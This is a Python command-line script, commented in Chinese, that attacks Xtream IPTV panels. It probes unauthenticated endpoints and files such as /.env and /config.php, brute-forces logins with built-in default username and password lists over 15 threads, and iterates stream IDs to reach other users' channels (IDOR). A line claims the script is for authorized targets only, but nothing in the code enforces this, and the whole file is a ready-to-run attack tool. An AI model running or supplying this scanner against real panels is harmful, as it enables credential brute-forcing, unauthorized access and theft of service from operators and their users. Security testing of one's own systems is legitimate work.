#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""enum.py - Xtream 面板越权/枚举测试（授权目标专用）。

检查项：
  1. 未授权接口访问：不加凭据直接请求 /player_api.php、/panel_api.php
  2. 弱口令/默认账号：常见用户名 + 常见密码组合
  3. 账号枚举：通过响应差异判断账号是否存在
  4. IDOR：改动 stream_id 越权访问他人频道
  5. 响应头/错误信息泄露：版本、路径、SQL 错误

仅用于自有/已授权测试环境。"""
import argparse, json, urllib.request, urllib.error, urllib.parse, concurrent.futures

UA = {"User-Agent": "Mozilla/5.0 AuditTool/1.0"}
TIMEOUT = 10

DEFAULT_USERS = ["admin", "root", "test", "user", "demo", "guest", "iptv", "admin123"]
DEFAULT_PASSES = ["admin", "123456", "password", "admin123", "1234", "test", "pass", "000000"]


def req(url):
    try:
        r = urllib.request.Request(url, headers=UA)
        with urllib.request.urlopen(r, timeout=TIMEOUT) as x:
            return x.status, x.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, str(e).encode()


def analyze_response(code, body):
    txt = body.decode("utf-8", "ignore")
    flags = []
    if code == 200:
        flags.append("HTTP200")
    if '"active":1' in txt or '"active":true' in txt or '"is_trial"' in txt:
        flags.append("VALID_ACCOUNT")
    if "exp_date" in txt:
        flags.append("HAS_EXP_DATE")
    low = txt.lower()
    for kw in ["sql", "mysql", "warning", "fatal", "path", "/home/", "trace", "exception"]:
        if kw in low:
            flags.append(f"LEAK:{kw}")
    return flags, txt[:160]


def unauthorized(base):
    print("\n=== 1) 未授权接口探测 ===")
    paths = [
        "/player_api.php",
        "/panel_api.php",
        "/get.php?type=m3u_plus",
        "/api.php",
        "/act/admin/",
        "/.env", "/config.php", "/server_status.php",
    ]
    for p in paths:
        c, b = req(base + p)
        flags, preview = analyze_response(c, b)
        print(f"  {p:35s} -> {c:4d} {flags} {'' if not preview else '| '+preview[:80]}")


def weak_login(base, users, passes):
    print("\n=== 2) 弱口令/默认账号爆破 ===")
    combos = [(u, p) for u in users for p in passes]

    def test(up):
        u, p = up
        url = f"{base}/player_api.php?username={urllib.parse.quote(u)}&password={urllib.parse.quote(p)}"
        c, b = req(url)
        flags, _ = analyze_response(c, b)
        return (u, p, c, flags)

    found = 0
    with concurrent.futures.ThreadPoolExecutor(max_workers=15) as ex:
        for u, p, c, flags in ex.map(test, combos):
            if "VALID_ACCOUNT" in flags or ("HTTP200" in flags and "exp_date" in "".join(flags)):
                print(f"  [HIT] {u}:{p} -> {c} {flags}")
                found += 1
    if not found:
        print(f"  未命中（测试 {len(combos)} 组）")


def idor(base, user, pwd, sid_start, count):
    print("\n=== 3) stream_id 越权/遍历（IDOR）===")
    u = urllib.parse.quote(user); p = urllib.parse.quote(pwd)
    ok = 0
    for sid in range(sid_start, sid_start + count):
        url = f"{base}/live/{u}/{p}/{sid}.m3u8"
        c, b = req(url)
        if c == 200 and b"#EXTM3U" in b:
            ok += 1
            if ok <= 10:
                print(f"  [OK] {sid}.m3u8 -> 200 可访问")
    print(f"  可访问 {ok}/{count} 个 stream_id")


def main():
    ap = argparse.ArgumentParser(description="Xtream 面板越权/枚举测试（授权目标）")
    ap.add_argument("--base", required=True)
    ap.add_argument("--mode", choices=["all", "unauth", "weak", "idor"], default="all")
    ap.add_argument("--user", default="USER")
    ap.add_argument("--pass", dest="pwd", default="PASS")
    ap.add_argument("--users", help="用户名字典文件")
    ap.add_argument("--pwlist", help="密码字典文件")
    ap.add_argument("--sid-start", type=int, default=1)
    ap.add_argument("--count", type=int, default=50)
    args = ap.parse_args()

    base = args.base.rstrip("/")
    users = open(args.users).read().splitlines() if args.users else DEFAULT_USERS
    passes = open(args.pwlist).read().splitlines() if args.pwlist else DEFAULT_PASSES

    if args.mode in ("all", "unauth"):
        unauthorized(base)
    if args.mode in ("all", "weak"):
        weak_login(base, [u.strip() for u in users if u.strip()], [p.strip() for p in passes if p.strip()])
    if args.mode in ("all", "idor"):
        idor(base, args.user, args.pwd, args.sid_start, args.count)


if __name__ == "__main__":
    main()
